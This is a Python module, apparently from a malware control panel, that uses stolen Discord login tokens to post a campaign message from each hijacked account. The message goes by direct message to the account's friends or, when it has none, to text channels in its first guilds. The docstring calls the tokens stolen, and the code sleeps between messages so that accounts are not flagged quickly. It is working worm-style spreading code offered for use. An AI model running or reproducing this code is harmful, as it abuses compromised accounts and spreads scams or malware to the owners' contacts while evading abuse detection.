"""Discord spread through stolen login tokens.

One token is one account. The spreader checks the token against `/users/@me`,
then posts the campaign text to the account's friends (DM channels) — or, when
the account has no friends, to the text channels of its first guilds. Every
request honours 429 `retry_after`, and the loop sleeps between messages so one
token does not get flagged in the first second.

`_api` is the only place that touches the network; tests swap it out.
"""

from __future__ import annotations

import asyncio
import logging

from aiohttp import ClientSession, ClientTimeout

log = logging.getLogger("panel.spread")

API = "https://discord.com/api/v9"
UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
)
DEFAULT_TIMEOUT = 20
MAX_429_RETRIES = 2
MAX_GUILDS = 3


def _headers(token: str) -> dict[str, str]:
    return {
        "Authorization": token,
        "User-Agent": UA,
        "Accept": "application/json",
        "Content-Type": "application/json",
    }


async def _api(session: ClientSession, method: str, path: str, token: str, body=None):
    """Returns (status, parsed-json-or-text). Status 0 means the request never landed."""
    url = API + path
    for attempt in range(MAX_429_RETRIES + 1):
        try:
            async with session.request(
                method,
                url,
                headers=_headers(token),
                json=body,
                timeout=ClientTimeout(total=DEFAULT_TIMEOUT),
            ) as resp:
                status = resp.status
                if status == 429 and attempt < MAX_429_RETRIES:
                    try:
                        payload = await resp.json()
                    except Exception:  # noqa: BLE001
                        payload = {}
                    wait = float(payload.get("retry_after") or 1.0)
                    await asyncio.sleep(min(max(wait, 0.5), 30.0))
                    continue
                if status in (200, 201, 204):
                    ctype = resp.headers.get("Content-Type", "")
                    if "json" in ctype:
                        return status, await resp.json()
                    return status, None
                text = await resp.text()
                return status, text[:300]
        except Exception as exc:  # noqa: BLE001 - one failed call must not kill the loop
            return 0, str(exc)[:200]
    return 0, "rate limited"


async def _guild_channels(session, token: str, api, limit: int) -> list[str]:
    """Text channels of the account's first guilds, for accounts with no friends."""
    out: list[str] = []
    status, guilds = await api(session, "GET", "/users/@me/guilds", token)
    if status != 200 or not isinstance(guilds, list):
        return out
    for guild in guilds[:MAX_GUILDS]:
        if not isinstance(guild, dict) or not guild.get("id"):
            continue
        status, channels = await api(
            session, "GET", f"/guilds/{guild['id']}/channels", token
        )
        if status != 200 or not isinstance(channels, list):
            continue
        for channel in channels:
            if not isinstance(channel, dict):
                continue
            if channel.get("type") in (0, 5) and channel.get("id"):
                out.append(str(channel["id"]))
                if len(out) >= limit:
                    return out
    return out


async def spread_token(
    session: ClientSession,
    token: str,
    message: str,
    limit: int = 20,
    delay: float = 1.5,
    api=_api,
) -> dict:
    """Posts `message` to up to `limit` recipients from one token's account."""
    result = {"username": "", "sent": 0, "failed": 0, "reason": ""}
    status, me = await api(session, "GET", "/users/@me", token)
    if status == 401:
        result["reason"] = "токен мёртв"
        return result
    if status != 200 or not isinstance(me, dict):
        result["reason"] = f"auth http {status}"
        return result
    result["username"] = str(me.get("username") or "")

    status, friends = await api(session, "GET", "/users/@me/relationships", token)
    targets: list[str] = []
    if status == 200 and isinstance(friends, list):
        for item in friends:
            if (
                isinstance(item, dict)
                and item.get("type") == 1
                and isinstance(item.get("user"), dict)
                and item["user"].get("id")
            ):
                targets.append(str(item["user"]["id"]))
    kind = "friends"
    if not targets:
        targets = await _guild_channels(session, token, api, limit)
        kind = "channels"

    for target in targets[:limit]:
        if kind == "friends":
            status, dm = await api(
                session,
                "POST",
                "/users/@me/channels",
                token,
                {"recipient_id": target},
            )
            if status not in (200, 201) or not isinstance(dm, dict) or not dm.get("id"):
                result["failed"] += 1
                continue
            channel_id = str(dm["id"])
        else:
            channel_id = target
        status, _ = await api(
            session,
            "POST",
            f"/channels/{channel_id}/messages",
            token,
            {"content": message},
        )
        if status in (200, 201):
            result["sent"] += 1
        else:
            result["failed"] += 1
        if delay:
            await asyncio.sleep(delay)
    return result


async def spread_tokens(
    tokens: list[str],
    message: str,
    limit: int = 20,
    delay: float = 1.5,
    api=_api,
) -> dict:
    """Runs every token one after another; never raises on a dead account."""
    totals = {
        "tokens": len(tokens),
        "alive": 0,
        "sent": 0,
        "failed": 0,
        "log": [],
    }
    if not tokens or not message:
        return totals

    timeout = ClientTimeout(total=DEFAULT_TIMEOUT + 10)
    async with ClientSession(timeout=timeout) as session:
        for token in tokens:
            try:
                res = await spread_token(
                    session, token, message, limit=limit, delay=delay, api=api
                )
            except Exception as exc:  # noqa: BLE001 - keep the campaign going
                log.warning("spread failed for a token: %s", exc)
                res = {"username": "", "sent": 0, "failed": 0, "reason": str(exc)[:120]}
            if res["username"]:
                totals["alive"] += 1
            totals["sent"] += res["sent"]
            totals["failed"] += res["failed"]
            totals["log"].append(
                (
                    res["username"] or "—",
                    res["sent"],
                    res["failed"],
                    res["reason"],
                )
            )
    return totals
